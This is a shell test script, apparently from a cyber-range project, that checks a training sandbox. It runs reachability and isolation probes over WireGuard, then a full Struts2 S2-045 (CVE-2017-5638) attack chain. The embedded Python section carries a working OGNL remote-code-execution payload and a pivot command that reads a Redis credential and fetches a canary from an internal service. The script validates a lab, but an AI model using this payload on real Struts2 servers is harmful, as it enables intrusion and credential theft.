#!/bin/sh
set -eu
umask 077

# campaign-L3-easy-e2e.sh
#
# Dual-mode:
#  - Driver mode (no arguments): load the Compose environment and exec the Go
#    acceptance gate (like tests/harness/pilot/competition-e2e.sh).
#  - Gate mode (two arguments): run the low-level Runner network-namespace +
#    WireGuard + S2-045 attack chain directly. This is what the Go test invokes
#    with a downloaded single-use WireGuard profile and the Sandbox CIDR.

if [ "$#" -eq 0 ]; then
	script_dir=$(CDPATH= cd -- "$(dirname -- "$0")" && pwd -P)
	repo_root=$(CDPATH= cd -- "$script_dir/../../.." && pwd -P)
	env_file=${CYBERFIELD_COMPOSE_ENV_FILE:-$repo_root/deploy/compose/.env}

	[ -f "$env_file" ] || { printf 'campaign-L3-easy-e2e: environment file not found: %s\n' "$env_file" >&2; exit 1; }
	while IFS= read -r line || [ -n "$line" ]; do
		case "$line" in ''|'#'*) continue ;; esac
		key=${line%%=*}
		[ "$key" != "$line" ] || { printf 'campaign-L3-easy-e2e: invalid environment line\n' >&2; exit 1; }
		case "$key" in CYBERFIELD_*) ;; *) printf 'campaign-L3-easy-e2e: unsupported environment key: %s\n' "$key" >&2; exit 1 ;; esac
		case "$key" in *[!A-Z0-9_]*) printf 'campaign-L3-easy-e2e: invalid environment key: %s\n' "$key" >&2; exit 1 ;; esac
		value=${line#*=}
		export "$key=$value"
	done <"$env_file"

	secrets_dir=${CYBERFIELD_HOME}/secrets
	export CYBERFIELD_ADMIN_TOKEN=$(cat "$secrets_dir/admin-token")
	export CYBERFIELD_SYSBOX_TOKEN=$(cat "$secrets_dir/sysbox-token")
	export CYBERFIELD_SYSBOX_AGENT_ID=${CYBERFIELD_SYSBOX_AGENT_ID:-cyberfield-single-host}

	export CYBERFIELD_CAMPAIGN_L3_EASY_E2E=1
	cd "$repo_root"
	exec go test ./tests/e2e -run '^TestCampaignL3EasyBlackBoxGate$' -count=1 -v -timeout "${CYBERFIELD_CAMPAIGN_L3_EASY_E2E_TIMEOUT:-95m}"
fi

profile_file=${1:-}
target_cidr=${2:-}
gateway_host=${CYBERFIELD_CAMPUS_GATEWAY_HOST:-10.250.0.1}
transport_host=${CYBERFIELD_CAMPUS_TRANSPORT_HOST:-192.0.2.1/30}
transport_runner=${CYBERFIELD_CAMPUS_TRANSPORT_RUNNER:-192.0.2.2/30}
transport_endpoint=${transport_host%/*}
ns="cyberfield-campus-$$"
suffix=$(printf '%s' "$$" | tail -c 7)
host_veth="cfh$suffix"
runner_veth="cfr$suffix"
canary_file="${TMPDIR:-/tmp}/cf-campus-canary-$$.txt"

fail() { echo "campaign-L3-easy e2e: $*" >&2; exit 1; }

cleanup() {
	if [ -n "$ns" ] && ip netns list 2>/dev/null | awk '{print $1}' | grep -Fxq "$ns"; then
		ip netns exec "$ns" wg-quick down "$profile_file" >/dev/null 2>&1 || true
		ip netns delete "$ns" >/dev/null 2>&1 || true
	fi
	ip link delete "$host_veth" >/dev/null 2>&1 || true
	rm -f "$profile_file" "$canary_file"
}
trap cleanup EXIT HUP INT TERM

[ "$(id -u)" -eq 0 ] || fail "run as root for real network namespace validation"
[ -n "$profile_file" ] || fail "usage: $0 <wireguard-profile> <target-cidr>"
[ -n "$target_cidr" ] || fail "usage: $0 <wireguard-profile> <target-cidr>"
[ -f "$profile_file" ] || fail "WireGuard profile not found: $profile_file"
[ "$transport_host" != "$transport_runner" ] || fail "transport host and Runner addresses must differ"
for command in curl ip python3 wg wg-quick sed awk grep tail; do command -v "$command" >/dev/null 2>&1 || fail "$command command is required"; done

# Point the profile at the local transport veth and keep the managed CIDR plus
# the gateway /32. A single-Sandbox gate has no peer CIDR to add.
sed -i "s|^AllowedIPs = .*|&, $gateway_host/32|" "$profile_file"
sed -i "s|^Endpoint = .*|Endpoint = $transport_endpoint:51820|" "$profile_file"

ip netns add "$ns"
ip netns exec "$ns" ip link set lo up
ip link add "$host_veth" type veth peer name "$runner_veth"
ip link set "$runner_veth" netns "$ns"
ip address add "$transport_host" dev "$host_veth"
ip link set "$host_veth" up
ip netns exec "$ns" ip address add "$transport_runner" dev "$runner_veth"
ip netns exec "$ns" ip link set "$runner_veth" up
ip netns exec "$ns" wg-quick up "$profile_file" >&2

edge_host=$(printf '%s' "$target_cidr" | awk -F/ '{split($1,a,"."); printf "%d.%d.%d.10",a[1],a[2],a[3]}')
portal_host=$(printf '%s' "$target_cidr" | awk -F/ '{split($1,a,"."); printf "%d.%d.%d.20",a[1],a[2],a[3]}')
cache_host=$(printf '%s' "$target_cidr" | awk -F/ '{split($1,a,"."); printf "%d.%d.%d.30",a[1],a[2],a[3]}')
monitor_host=$(printf '%s' "$target_cidr" | awk -F/ '{split($1,a,"."); printf "%d.%d.%d.40",a[1],a[2],a[3]}')
records_host=$(printf '%s' "$target_cidr" | awk -F/ '{split($1,a,"."); printf "%d.%d.%d.50",a[1],a[2],a[3]}')

# 1) Reachability: the Edge public gateway must answer on its documented port.
ip netns exec "$ns" curl --connect-timeout 5 --max-time 10 -fsS "http://$edge_host:8080/" >/dev/null || fail "Edge gateway unreachable at $edge_host:8080"

# 2) Isolation: the Runner must NOT reach the internal zones directly. Each of
# these is expected to fail (connection dropped by the per-node firewalls).
probe_fail() {
	label=$1
	shift
	if ip netns exec "$ns" curl --connect-timeout 3 --max-time 5 -fsS "$@" >/dev/null 2>&1; then
		fail "$label unexpectedly reachable"
	fi
	echo "campaign-L3-easy e2e: $label correctly unreachable" >&2
}
probe_fail portal "http://$portal_host:8080/"
probe_fail cache "http://$cache_host:6379/"
probe_fail monitor "http://$monitor_host:3000/"
probe_fail records "http://$records_host:8084/health"

# 3) Attack chain through the Edge proxy: OGNL proof, then full RCE to recover
# the canary from the protected Records endpoint.
edge_url="http://$edge_host:8080"
ip netns exec "$ns" python3 - "$edge_url" "$canary_file" "$cache_host" "$records_host" <<'PY'
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

edge = sys.argv[1]
canary_file = sys.argv[2]
cache_host = sys.argv[3]
records_host = sys.argv[4]

# The pivot command runs ON the Portal node: it reads the Redis credential and
# calls the protected Records endpoint. Peer addresses are derived from the
# sandbox CIDR (cache=.30, records=.50) because Docker DNS does not resolve
# network aliases on the Sysbox NAT network.
pivot = r'''cred=$(redis-cli -h {cache_ip} -p 6379 GET records:api:credential 2>/dev/null || python -c 'import socket; s=socket.create_connection(("{cache_ip}",6379)); s.sendall("GET records:api:credential\r\n"); print(s.recv(1024).splitlines()[-1])'); curl -s -H "Authorization: Bearer $cred" http://{records_ip}:8084/api/internal/canary'''.format(cache_ip=cache_host, records_ip=records_host)

# Known S2-045 (CVE-2017-5638) OGNL payload. Only <PIVOT_CMD> is substituted,
# URL-encoded for placement in the Content-Type header.
ognl_template = r'''%{(#_='multipart/form-data').(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).(#_memberAccess?(#_memberAccess=#dm):((#container=#context['com.opensymphony.xwork2.ActionContext.container']).(#ognlUtil=#container.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class)).(#ognlUtil.getExcludedPackageNames().clear()).(#ognlUtil.getExcludedClasses().clear()).(#context.setMemberAccess(#dm)))).(#cmd='<PIVOT_CMD>').(#cmd=@java.net.URLDecoder@decode(#cmd,'UTF-8')).(#iswin=(@java.lang.System@getProperty('os.name').toLowerCase().contains('win'))).(#cmds=(#iswin?{'cmd','/c',#cmd}:{'/bin/sh','-c',#cmd})).(#p=new java.lang.ProcessBuilder(#cmds)).(#p.redirectErrorStream(true)).(#process=#p.start()).(#is=#process.getInputStream()).(#out=@org.apache.commons.io.IOUtils@toString(#is)).(#out=#out.trim()).(#context['com.opensymphony.xwork2.dispatcher.HttpServletResponse'].addHeader('X-Canary',#out))}'''

ognl_check = "%{#context['com.opensymphony.xwork2.dispatcher.HttpServletResponse'].addHeader('vulhub',233*233)}.multipart/form-data"
rce_content_type = ognl_template.replace("<PIVOT_CMD>", urllib.parse.quote(pivot, safe=""))


def post(content_type):
    request = urllib.request.Request(
        edge + "/legacy/",
        method="POST",
        data=b"",
        headers={"Content-Type": content_type},
    )
    try:
        response = urllib.request.urlopen(request, timeout=15)
        return response.status, response.headers, response.read()
    except urllib.error.HTTPError as error:
        return error.code, error.headers, error.read()


status, headers, _ = post(ognl_check)
vulhub = headers.get("vulhub")
if vulhub != "54289":
    sys.stderr.write("campaign-L3-easy e2e: OGNL evaluation check failed (vulhub=%r, status=%d)\n" % (vulhub, status))
    sys.exit(1)

status, headers, _ = post(rce_content_type)
canary = headers.get("X-Canary") or ""
match = re.search(r"canary\{[^{}\s]+\}", canary)
if match is None:
    sys.stderr.write("campaign-L3-easy e2e: canary not found in RCE response (status=%d)\n" % status)
    sys.stderr.write(repr(canary))
    sys.exit(1)
with open(canary_file, "w", encoding="utf-8") as stream:
    stream.write(match.group(0))
PY

canary=$(cat "$canary_file")
[ -n "$canary" ] || fail "attack chain did not recover a canary"
echo "campaign-L3-easy e2e: canary recovered through Edge -> Struts2 S2-045 -> Redis -> Records" >&2
printf '%s\n' "$canary"
